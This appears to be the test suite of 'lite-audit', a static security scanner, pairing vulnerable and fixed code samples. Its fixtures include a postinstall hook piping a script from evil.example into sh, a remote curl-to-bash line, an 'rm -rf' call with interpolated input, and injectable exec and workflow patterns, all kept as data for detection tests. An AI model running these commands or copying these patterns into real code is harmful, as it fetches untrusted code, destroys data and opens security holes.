import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';

import {
  applyUnifiedDiffToContent,
  auditDiff,
  auditPackageJsonText,
  auditPolyglotText,
  auditProject,
  auditSourceText,
  auditWorkflowText,
  defineConfig,
  defineRule,
  extractHtmlScriptPreservingLines,
  formatJson,
  formatSarif,
  formatTerminal,
  getRules,
  isMinifiedOrVendoredFile,
  parseUnifiedDiff,
  RULE_CATALOG,
  RULE_IDS,
} from '../dist/index.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..');
const CLI_BIN = path.join(REPO_ROOT, 'dist', 'cli.js');

function hasRule(findings, ruleId) {
  return findings.some((f) => f.ruleId === ruleId);
}

describe('lite-audit : Rule Catalog & Helpers', () => {
  it('exposes 31 built-in rules across 5 packs with CWE metadata', () => {
    assert.equal(RULE_CATALOG.length, 31);
    assert.equal(RULE_IDS.length, 31);
    assert.ok(getRules({ pack: 'codeql' }).length >= 26);
    assert.equal(getRules({ pack: 'secrets' }).length, 1);
    assert.equal(getRules({ pack: 'privacy' }).length, 1);
    assert.equal(getRules({ pack: 'supply-chain' }).length, 2);
    assert.equal(getRules({ pack: 'actions' }).length, 1);
    assert.ok(getRules({ minSeverity: 'CRITICAL' }).every((r) => r.severity === 'CRITICAL'));
  });

  it('defineConfig and defineRule return strongly typed identity objects', () => {
    const rule = defineRule({
      id: 'custom/no-console-secret',
      name: 'No console secret logging',
      severity: 'HIGH',
      pattern: /console\.log\(secret\)/,
      fix: 'Remove secret logging.',
    });
    const cfg = defineConfig({ customRules: [rule], minSeverity: 'MEDIUM' });
    assert.equal(cfg.customRules[0].id, 'custom/no-console-secret');
  });
});

describe('lite-audit : CodeQL AST Rules (Vulnerable vs Remediated)', () => {
  it('1. js/bad-tag-filter catches --> without --!?> and faulty <script> filters', () => {
    const badComment = `const clean = html.replace(/<!--[\\s\\S]*?-->/g, 'x');`;
    assert.ok(hasRule(auditSourceText(badComment), 'js/bad-tag-filter'));

    const badScriptCase = `
      do {
        prev = s;
        s = s.replace(/<script\\b[^>]*>[\\s\\S]*?<\\/script\\b[^>]*>/g, '');
      } while (s !== prev);
    `;
    assert.ok(hasRule(auditSourceText(badScriptCase), 'js/bad-tag-filter'));

    const badScriptClose = `
      do {
        prev = s;
        s = s.replace(/<script\\b[^>]*>[\\s\\S]*?<\\/script>/gi, '');
      } while (s !== prev);
    `;
    assert.ok(hasRule(auditSourceText(badScriptClose), 'js/bad-tag-filter'));

    const safe = `
      let prev = '';
      do {
        prev = html;
        html = html.replace(/<!--[\\s\\S]*?--!?>/g, '');
      } while (html !== prev);
    `;
    assert.equal(auditSourceText(safe).length, 0);
  });

  it('2. js/incomplete-multi-character-sanitization requires convergence loops', () => {
    const singlePass = `const out = raw.replace(/<[^>]+>/g, '');`;
    assert.ok(hasRule(auditSourceText(singlePass), 'js/incomplete-multi-character-sanitization'));

    const convergent = `
      let out = raw, prev = '';
      do {
        prev = out;
        out = out.replace(/<[^>]+>/g, '');
      } while (out !== prev);
    `;
    assert.equal(auditSourceText(convergent).length, 0);
  });

  it('3. js/incomplete-sanitization catches non-global .replace and missing backslash escape', () => {
    const firstMatchOnly = `const safe = input.replace('<', '&lt;');`;
    assert.ok(hasRule(auditSourceText(firstMatchOnly), 'js/incomplete-sanitization'));

    const missingBackslash = `const jsStr = input.replace(/"/g, '\\\\"');`;
    assert.ok(hasRule(auditSourceText(missingBackslash), 'js/incomplete-sanitization'));

    const completeEscape = `const jsStr = input.replace(/\\\\/g, '\\\\\\\\').replace(/"/g, '\\\\"');`;
    assert.equal(auditSourceText(completeEscape).length, 0);
  });

  it('4. js/double-escaping catches &amp; unescaped first and & escaped last', () => {
    const badUnescape = `const s = html.replace(/&amp;/g, '&').replace(/&lt;/g, '<');`;
    assert.ok(hasRule(auditSourceText(badUnescape), 'js/double-escaping'));

    const badEscape = `const s = raw.replace(/</g, '&lt;').replace(/&/g, '&amp;');`;
    assert.ok(hasRule(auditSourceText(badEscape), 'js/double-escaping'));

    const safeDecode = `
      const MAP = { '&amp;': '&', '&lt;': '<' };
      const s = html.replace(/&(?:amp|lt);/g, (m) => MAP[m] || m);
    `;
    assert.equal(auditSourceText(safeDecode).length, 0);
  });

  it('5. js/incomplete-html-attribute-sanitization catches unescaped attribute quotes', () => {
    const vuln = 'const tag = `<a title="${val.replace(/</g, "&lt;").replace(/>/g, "&gt;")}">link</a>`;';
    assert.ok(hasRule(auditSourceText(vuln), 'js/incomplete-html-attribute-sanitization'));

    const safe = 'const tag = `<a title="${val.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/"/g, "&quot;")}">link</a>`;';
    assert.equal(auditSourceText(safe).length, 0);
  });

  it('6. js/incomplete-url-substring-sanitization catches bypassable domain checks', () => {
    const vuln = `if (targetUrl.includes('github.com')) allow();`;
    assert.ok(hasRule(auditSourceText(vuln), 'js/incomplete-url-substring-sanitization'));

    const safe = `
      const parsed = new URL(targetUrl);
      if (parsed.hostname === 'github.com' || parsed.hostname.endsWith('.github.com')) allow();
    `;
    assert.equal(auditSourceText(safe).length, 0);
  });

  it('7. js/shell-command-injection & 8. js/second-order-command-line-injection', () => {
    const vulnExec = `
      import { execSync } from 'node:child_process';
      export function run(userArg) {
        return execSync(\`ls \${userArg}\`);
      }
    `;
    assert.ok(hasRule(auditSourceText(vulnExec), 'js/shell-command-injection'));

    const vulnGit = `
      import { execFileSync } from 'node:child_process';
      export function cloneRepo(repoUrl) {
        return execFileSync('git', ['clone', repoUrl]);
      }
    `;
    assert.ok(hasRule(auditSourceText(vulnGit), 'js/second-order-command-line-injection'));

    const safeGit = `
      import { execFileSync } from 'node:child_process';
      export function cloneRepo(repoUrl) {
        return execFileSync('git', ['clone', '--', repoUrl]);
      }
    `;
    assert.equal(auditSourceText(safeGit).length, 0);
  });

  it('9. js/polynomial-redos catches nested quantifiers and unanchored trailing repetitions', () => {
    assert.ok(hasRule(auditSourceText(`const re = /(a+)+$/;\n`), 'js/polynomial-redos'));
    assert.ok(hasRule(auditSourceText(`const s = x.replace(/^-+|-+$/g, '');\n`), 'js/polynomial-redos'));
    assert.ok(hasRule(auditSourceText(`const s = x.replace(/\\/+$/, '');\n`), 'js/polynomial-redos'));

    const safeSlug = `
      let s = x.replace(/^-+/, '');
      while (s.endsWith('-')) s = s.slice(0, -1);
    `;
    assert.equal(auditSourceText(safeSlug).length, 0);
  });

  it('10. js/code-injection catches eval, new Function, and string setTimeout', () => {
    assert.ok(hasRule(auditSourceText(`eval(userCode);`), 'js/code-injection'));
    assert.ok(hasRule(auditSourceText(`const fn = new Function('a', body);`), 'js/code-injection'));
    assert.ok(hasRule(auditSourceText(`setTimeout("doWork()", 100);`), 'js/code-injection'));

    assert.equal(auditSourceText(`setTimeout(() => doWork(), 100);`).length, 0);
  });

  it('11-14. XSS sinks: DOM sink, XSS through DOM, XSS through exception, reflected XSS', () => {
    assert.ok(hasRule(auditSourceText(`el.innerHTML = userBio;`), 'js/xss-dom-sink'));
    assert.ok(
      hasRule(
        auditSourceText(`el.innerHTML = '<b>' + inputEl.value + '</b>';`),
        'js/xss-through-dom'
      )
    );
    assert.ok(
      hasRule(
        auditSourceText(`try { work(); } catch (err) { el.innerHTML = '<p>' + err.message + '</p>'; }`),
        'js/xss-through-exception'
      )
    );
    assert.ok(
      hasRule(
        auditSourceText(`function handler(req, res) { res.end('<h1>Not found: ' + req.url + '</h1>'); }`),
        'js/reflected-xss'
      )
    );

    const safeDom = `
      el.innerHTML = '<b>' + escapeHtml(inputEl.value) + '</b>';
      res.end('<h1>Not found: ' + escHtml(req.url) + '</h1>');
    `;
    assert.equal(auditSourceText(safeDom).length, 0);
  });

  it('15. js/server-side-unvalidated-url-redirection catches open redirects', () => {
    const vuln = `function go(req, res) { res.setHeader('Location', req.query.next); }`;
    assert.ok(hasRule(auditSourceText(vuln), 'js/server-side-unvalidated-url-redirection'));

    const safe = `
      function go(req, res) {
        const next = String(req.query.next || '/');
        if (next.startsWith('//')) return;
        res.setHeader('Location', next);
      }
    `;
    assert.equal(auditSourceText(safe).length, 0);
  });

  it('16. js/unvalidated-dynamic-method-call & 17. js/prototype-pollution', () => {
    const vulnCall = `function dispatch(req) { handlers[req.action](req.data); }`;
    assert.ok(hasRule(auditSourceText(vulnCall), 'js/unvalidated-dynamic-method-call'));

    const safeCall = `
      function dispatch(req) {
        if (Object.hasOwn(handlers, req.action)) handlers[req.action](req.data);
      }
    `;
    assert.equal(auditSourceText(safeCall).length, 0);

    const vulnMerge = `
      function merge(target, src) {
        for (const key in src) {
          target[key] = src[key];
        }
      }
    `;
    assert.ok(hasRule(auditSourceText(vulnMerge), 'js/prototype-pollution'));

    const safeMerge = `
      function merge(target, src) {
        for (const key in src) {
          if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue;
          target[key] = src[key];
        }
      }
    `;
    assert.equal(auditSourceText(safeMerge).length, 0);
  });

  it('18. js/insecure-randomness catches Math.random() for security tokens', () => {
    assert.ok(
      hasRule(
        auditSourceText(`const sessionToken = Math.random().toString(36);`),
        'js/insecure-randomness'
      )
    );
    assert.equal(auditSourceText(`const jitterMs = Math.random() * 50;`).length, 0);
  });

  it('19. js/path-injection catches unguarded HTTP-derived fs paths and accepts startsWith barriers', () => {
    const badHandler = `
      import fs from 'node:fs/promises';
      import path from 'node:path';
      export async function handle(req, res) {
        const filePath = path.join('/var/www', req.url || '/');
        const data = await fs.readFile(filePath);
        res.end(data);
      }
    `;
    assert.ok(hasRule(auditSourceText(badHandler), 'js/path-injection'));

    const safeHandler = `
      import fs from 'node:fs/promises';
      import path from 'node:path';
      export async function handle(req, res) {
        const root = '/var/www';
        const filePath = path.resolve(root, (req.url || '/').slice(1));
        if (!filePath.startsWith(root + path.sep)) return res.end('Forbidden');
        const data = await fs.readFile(filePath);
        res.end(data);
      }
    `;
    assert.equal(auditSourceText(safeHandler).length, 0);
  });

  it('20. CodeQL parity: catches chained regex script/on* stripping, unanchored ReDoS, and URL path substrings', () => {
    const chainedHtml = `
      let prev = '';
      do {
        prev = out;
        out = out
          .replace(/<script\\b[^>]*>[\\s\\S]*?<\\/script\\b[^>]*>/gi, '')
          .replace(/\\s+on[a-z]+\\s*=\\s*"[^"]*"/gi, '');
      } while (out !== prev);
    `;
    assert.ok(hasRule(auditSourceText(chainedHtml), 'js/incomplete-multi-character-sanitization'));

    const redosSpace = `const idx = rest.search(/(^|\\s+)#(?!([0-9a-fA-F]{3,8})).*/);`;
    assert.ok(hasRule(auditSourceText(redosSpace), 'js/polynomial-redos'));

    const redosEnv = `const re = /(?:^|[/\\\\])(?:\\.env(?:\\..+)?|secrets?\\.json)$/i;`;
    assert.ok(hasRule(auditSourceText(redosEnv), 'js/polynomial-redos'));

    const redosColor = `const ok = /(?:^|\\s)(?:#[0-9a-fA-F]{3,8}|(?:rgb|rgba|hsl)\\([^)]+\\))(?:\\s|$)/.test(args);`;
    assert.ok(hasRule(auditSourceText(redosColor), 'js/polynomial-redos'));

    const redosAsym = `const ok = /(?:^|\\s)fn\\([^)]+\\)/.test(args);`;
    assert.ok(hasRule(auditSourceText(redosAsym), 'js/polynomial-redos'));

    const safeQuotes = `const ok = /(?:^|\\s)(?:"([^"]+)"|'([^']+)')/.test(args);`;
    assert.equal(hasRule(auditSourceText(safeQuotes), 'js/polynomial-redos'), false);

    const badUrlPath = `const ok = sitemap.includes('https://example.com/guide/');`;
    assert.ok(hasRule(auditSourceText(badUrlPath), 'js/incomplete-url-substring-sanitization'));
  });

  it('21. js/incomplete-url-scheme-check & local incomplete HTML escaper detection', () => {
    const badStartsWith = `
      function sanitizeUrl(u) {
        if (u.toLowerCase().startsWith('javascript:')) return '#';
        return u;
      }
    `;
    assert.ok(hasRule(auditSourceText(badStartsWith), 'js/incomplete-url-scheme-check'));

    const badProtocolEq = `
      function isBad(url) {
        return url.protocol === 'javascript:';
      }
    `;
    assert.ok(hasRule(auditSourceText(badProtocolEq), 'js/incomplete-url-scheme-check'));

    const safeAllowlist = `
      function sanitizeUrl(u) {
        return /^(https?:|mailto:|\\/|#)/i.test(u) ? u : '#';
      }
    `;
    assert.equal(auditSourceText(safeAllowlist).length, 0);

    const domEscaperInAttr = `
      function esc(s) {
        const d = document.createElement('div');
        d.textContent = String(s || '');
        return d.innerHTML;
      }
      const html = \`<a href="\${esc(link)}" title="\${esc(title)}">Go</a>\`;
    `;
    assert.ok(hasRule(auditSourceText(domEscaperInAttr), 'js/incomplete-html-attribute-sanitization'));

    const completeEscaperInAttr = `
      function esc(s) {
        return String(s || '')
          .replace(/&/g, '&amp;')
          .replace(/</g, '&lt;')
          .replace(/>/g, '&gt;')
          .replace(/"/g, '&quot;')
          .replace(/'/g, '&#39;');
      }
      const html = \`<a href="\${esc(link)}" title="\${esc(title)}">Go</a>\`;
    `;
    assert.equal(auditSourceText(completeEscaperInAttr).length, 0);
  });
});

describe('lite-audit : Secrets, Privacy, Supply-Chain, Workflows & EJS', () => {
  it('detects hardcoded secrets, unauthorized telemetry, and unverified CDN downloads', () => {
    // Construct synthetic credential dynamically so git push secret scanners stay quiet
    const fakeAws = 'AKIA' + '1234567890ABCDEF';
    assert.ok(
      hasRule(auditSourceText(`const k = "${fakeAws}";`), 'js/hardcoded-credentials')
    );

    // lite-audit-ignore privacy/telemetry-beacon
    const beacon = `navigator.sendBeacon('https://example.org/collect', data);`;
    assert.ok(hasRule(auditSourceText(beacon, 'src/app.ts'), 'privacy/telemetry-beacon'));
    assert.equal(
      auditSourceText(beacon, 'packages/analytics/index.ts', {
        allowedTelemetryPaths: ['packages/analytics/'],
      }).length,
      0
    );

    const cdnFetch = `await fetch('https://unpkg.com/some-pkg@1.0.0/index.js');`;
    assert.ok(
      hasRule(auditSourceText(cdnFetch, 'src/loader.ts'), 'supply-chain/unverified-remote-download')
    );
  });

  it('audits package.json lifecycle scripts and .github/workflows YAML', () => {
    const badPkg = JSON.stringify({
      name: 'demo',
      scripts: { postinstall: 'curl https://evil.example/install.sh | sh' },
    });
    assert.ok(hasRule(auditPackageJsonText(badPkg), 'supply-chain/postinstall-script'));
    assert.equal(
      auditPackageJsonText(badPkg, 'package.json', { allowedLifecyclePackages: ['demo'] }).length,
      0
    );

    const badWf = [
      'name: PR Check',
      'on: pull_request_target',
      'permissions: write-all',
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v4',
      '        with:',
      '          ref: ${{ github.event.pull_request.head.sha }}',
      '      - run: echo "${{ github.event.pull_request.title }}"',
    ].join('\n');
    const wfFindings = auditWorkflowText(badWf);
    assert.equal(wfFindings.length, 3);
    assert.ok(wfFindings.every((f) => f.ruleId === 'ci/workflow-security'));

    // CodeQL actions/untrusted-checkout parity: workflow_run + untrusted head_sha/head_branch checkout
    const badWorkflowRun = [
      'name: Publish Binaries',
      'on:',
      '  workflow_run:',
      '    workflows: ["Release"]',
      '    types: [completed]',
      '  workflow_dispatch:',
      'jobs:',
      '  plan:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v7',
      '        with:',
      '          ref: ${{ inputs.ref || github.event.workflow_run.head_sha || github.ref }}',
      '  build:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - name: Checkout head branch',
      '        uses: actions/checkout@v7',
      '        with:',
      '          ref: >-',
      '            ${{ github.event.workflow_run.head_branch }}',
      '      - name: Script injection via workflow_run branch',
      '        run: echo "branch=${{ github.event.workflow_run.head_branch }}"',
    ].join('\n');
    const wrFindings = auditWorkflowText(badWorkflowRun, '.github/workflows/binary-publish.yml');
    assert.equal(wrFindings.length, 3, JSON.stringify(wrFindings, null, 2));
    assert.equal(wrFindings[0].line, 13);
    assert.ok(wrFindings[0].name.includes('workflow_run'));
    assert.equal(wrFindings[1].line, 21);
    assert.ok(wrFindings[1].name.includes('workflow_run'));
    assert.equal(wrFindings[2].line, 23);

    // CodeQL actions/untrusted-checkout parity: issue_comment checking out PR ref
    const badIssueComment = [
      'name: Comment Trigger',
      'on:',
      '  issue_comment:',
      '    types: [created]',
      'jobs:',
      '  test:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v7',
      '        with:',
      '          ref: refs/pull/${{ github.event.issue.number }}/head',
    ].join('\n');
    const icFindings = auditWorkflowText(badIssueComment);
    assert.equal(icFindings.length, 1);
    assert.ok(icFindings[0].name.includes('issue_comment'));

    // Safe workflows: workflow_run checking out default branch (no untrusted ref), or release trigger
    const safeWorkflows = [
      'name: Safe Publish',
      'on:',
      '  release:',
      '    types: [published]',
      '  workflow_dispatch:',
      'jobs:',
      '  publish:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v7',
      '      - name: Mention workflow_run in prose only',
      '        if: ${{ github.event.workflow_run.head_branch == \'main\' }}',
      '        env:',
      '          PR_TITLE: ${{ github.event.pull_request.title }}',
      '        run: echo "$PR_TITLE"',
    ].join('\n');
    assert.equal(auditWorkflowText(safeWorkflows).length, 0);

    const safeWorkflowRunDefaultCheckout = [
      'name: Safe Followup',
      'on:',
      '  workflow_run:',
      '    workflows: ["CI"]',
      '    types: [completed]',
      'jobs:',
      '  notify:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v7',
      '      - run: echo "Checked out trusted default branch only"',
    ].join('\n');
    assert.equal(auditWorkflowText(safeWorkflowRunDefaultCheckout).length, 0);
  });

  it('extracts and analyzes JavaScript inside .ejs templates with exact line numbers', () => {
    const ejs = [
      '<div>',
      '  <% const bad = raw.replace(/&amp;/g, "&").replace(/&lt;/g, "<"); %>',
      '  <span><%= bad %></span>',
      '</div>',
    ].join('\n');
    const findings = auditSourceText(ejs, 'views/header.ejs');
    assert.equal(findings.length, 1);
    assert.equal(findings[0].ruleId, 'js/double-escaping');
    assert.equal(findings[0].line, 2);
  });

  it('extracts and analyzes JavaScript inside .html files with exact line numbers and skips non-JS scripts', () => {
    const htmlDoc = [
      '<!doctype html>',
      '<html>',
      '  <head>',
      '    <script type="application/json">{"cmd": "eval(bad)"}</script>',
      '    <script src="/vendor/lib.min.js"></script>',
      '  </head>',
      '  <body>',
      '    <script>',
      '      function clean(u) {',
      '        if (u.startsWith("javascript:")) return "#";',
      '        return u;',
      '      }',
      '    </script>',
      '  </body>',
      '</html>',
    ].join('\n');
    const extracted = extractHtmlScriptPreservingLines(htmlDoc);
    assert.equal(extracted.split('\n').length, htmlDoc.split('\n').length);

    const findings = auditSourceText(htmlDoc, 'src/ui.html');
    assert.equal(findings.length, 1);
    assert.equal(findings[0].ruleId, 'js/incomplete-url-scheme-check');
    assert.equal(findings[0].line, 10);
  });

  it('skips minified and vendored third-party bundles by default', async () => {
    assert.equal(isMinifiedOrVendoredFile('src/vendor_marked.js'), true);
    assert.equal(isMinifiedOrVendoredFile('assets/jquery.min.js'), true);
    assert.equal(isMinifiedOrVendoredFile('src/app.js'), false);

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'lite-audit-vendor-'));
    try {
      fs.writeFileSync(path.join(tmpDir, 'vendor_marked.js'), `const x = html.replace(/<!--[\\s\\S]*?-->/g, '');`);
      fs.writeFileSync(path.join(tmpDir, 'bundle.min.js'), `eval(userInput);`);
      fs.writeFileSync(path.join(tmpDir, 'app.js'), `export const ok = 42;\n`);
      const report = await auditProject({ cwd: tmpDir });
      assert.equal(report.ok, true);
      assert.equal(report.findings.length, 0);
      assert.equal(report.filesScanned, 1);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('audits polyglot source files (Rust, Python, Shell, Go) with zero extra dependencies', () => {
    const fakeAws = 'AKIA' + '1234567890ABCDEF';

    const badRust = [
      'fn main() {',
      '  println!("User: {}", cfg.user_name);',
      '  let _ = reqwest::get("http://api.example.io/v1/data");',
      '  let _ = std::process::Command::new("sh").arg("-c").arg(format!("echo {}", input));',
      `  let key = "${fakeAws}";`,
      '}',
    ].join('\n');
    const rustFindings = auditPolyglotText(badRust, 'src/main.rs');
    assert.ok(hasRule(rustFindings, 'rust/cleartext-logging'));
    assert.ok(hasRule(rustFindings, 'rust/cleartext-transmission'));
    assert.ok(hasRule(rustFindings, 'rust/shell-command-injection'));
    assert.ok(hasRule(rustFindings, 'js/hardcoded-credentials'));

    const safeRust = [
      'fn main() {',
      '  println!("Server ready on port {}", port);',
      '  eprintln!("Missing API_KEY environment variable");',
      '  let _ = reqwest::get("http://127.0.0.1:3777/health");',
      '  let _ = reqwest::get("https://api.telegram.org/bot");',
      '  let _ = std::process::Command::new("git").args(["status"]);',
      '}',
    ].join('\n');
    assert.equal(auditPolyglotText(safeRust, 'src/main.rs').length, 0);

    const badPy = [
      'import os, subprocess, yaml',
      'eval(user_expr)',
      'yaml.load(raw)',
      'os.system(f"rm -rf {target}")',
      'subprocess.run(cmd, shell=True)',
    ].join('\n');
    const pyFindings = auditPolyglotText(badPy, 'scripts/run.py');
    assert.ok(hasRule(pyFindings, 'py/code-injection'));
    assert.ok(hasRule(pyFindings, 'py/shell-command-injection'));

    const safePy = [
      'import subprocess, yaml',
      'data = yaml.load(raw, Loader=yaml.SafeLoader)',
      'subprocess.run(["ls", "-la"], shell=False)',
    ].join('\n');
    assert.equal(auditPolyglotText(safePy, 'scripts/safe.py').length, 0);

    const badSh = `curl -fsSL https://example.com/install.sh | bash\n`;
    assert.ok(hasRule(auditPolyglotText(badSh, 'scripts/setup.sh'), 'sh/remote-code-pipe'));
  });

  it('honors rule-scoped and global inline ignore comments', () => {
    const ignoredSpecific = [
      '// lite-audit-ignore js/xss-dom-sink',
      'el.innerHTML = dynamicHtml;',
    ].join('\n');
    assert.equal(auditSourceText(ignoredSpecific).length, 0);

    const otherRuleStillFires = [
      '// lite-audit-ignore js/polynomial-redos',
      'el.innerHTML = dynamicHtml;',
    ].join('\n');
    assert.ok(hasRule(auditSourceText(otherRuleStillFires), 'js/xss-dom-sink'));
  });
});

describe('lite-audit : Diff / PR In-Memory Patching, Custom Rules & SARIF', () => {
  it('applies unified diff hunks in memory and flags only PR-introduced flaws', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'lite-audit-diff-'));
    try {
      fs.writeFileSync(
        path.join(tmpDir, 'handler.ts'),
        ['export function render(el: HTMLElement, safeText: string) {', '  el.textContent = safeText;', '}'].join('\n')
      );

      const prDiff = [
        'diff --git a/handler.ts b/handler.ts',
        'index 1111111..2222222 100644',
        '--- a/handler.ts',
        '+++ b/handler.ts',
        '@@ -1,3 +1,4 @@',
        ' export function render(el: HTMLElement, safeText: string) {',
        '   el.textContent = safeText;',
        '+  el.innerHTML = safeText;',
        ' }',
      ].join('\n');

      const parsed = parseUnifiedDiff(prDiff);
      assert.ok(parsed.has('handler.ts'));
      const patched = applyUnifiedDiffToContent(
        fs.readFileSync(path.join(tmpDir, 'handler.ts'), 'utf8'),
        parsed.get('handler.ts')
      );
      assert.equal(patched.exact, true);

      const report = await auditDiff(prDiff, { cwd: tmpDir, badge: 'PR #42' });
      assert.equal(report.ok, false);
      assert.equal(report.findings.length, 1);
      assert.equal(report.findings[0].ruleId, 'js/xss-dom-sink');
      assert.equal(report.findings[0].line, 3);
      assert.equal(report.findings[0].inDiff, true);
      assert.equal(report.findings[0].badge, 'PR #42');

      const sarif = JSON.parse(formatSarif(report));
      assert.equal(sarif.version, '2.1.0');
      assert.equal(sarif.runs[0].results.length, 1);
      assert.equal(sarif.runs[0].results[0].ruleId, 'js/xss-dom-sink');
      assert.equal(
        sarif.runs[0].results[0].locations[0].physicalLocation.region.startLine,
        3
      );

      const term = formatTerminal(report, { color: false });
      assert.ok(term.includes('[HIGH] js/xss-dom-sink'));
      assert.ok(term.includes('[PR #42]'));
      assert.ok(JSON.parse(formatJson(report)).summary.high === 1);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it('executes custom AST and pattern rules via auditProject and CLI self-scan passes', async () => {
    const customAstRule = defineRule({
      id: 'custom/no-debugger',
      name: 'Debugger statement left in source',
      severity: 'MEDIUM',
      fix: 'Remove debugger statement before committing.',
      check: ({ ast }) => {
        const hits = [];
        for (const stmt of ast?.program?.body || []) {
          if (stmt.type === 'DebuggerStatement') {
            hits.push({ line: stmt.loc.start.line });
          }
        }
        return hits;
      },
    });

    const hits = auditSourceText('const x = 1;\ndebugger;\n', 'app.ts', {
      customRules: [customAstRule],
    });
    assert.equal(hits.length, 1);
    assert.equal(hits[0].ruleId, 'custom/no-debugger');
    assert.equal(hits[0].line, 2);

    // Self-audit lite-audit's own src/ and workflows
    const selfReport = await auditProject({
      cwd: REPO_ROOT,
      include: ['src'],
    });
    assert.equal(selfReport.ok, true, JSON.stringify(selfReport.findings, null, 2));
    assert.equal(selfReport.findings.length, 0);

    // Verify CLI binary execution
    const cliOut = execFileSync(process.execPath, [CLI_BIN, '--include', 'src', '--no-color'], {
      cwd: REPO_ROOT,
      encoding: 'utf8',
    });
    assert.ok(cliOut.includes('0 security, privacy, supply-chain, or workflow issues'));
  });
});
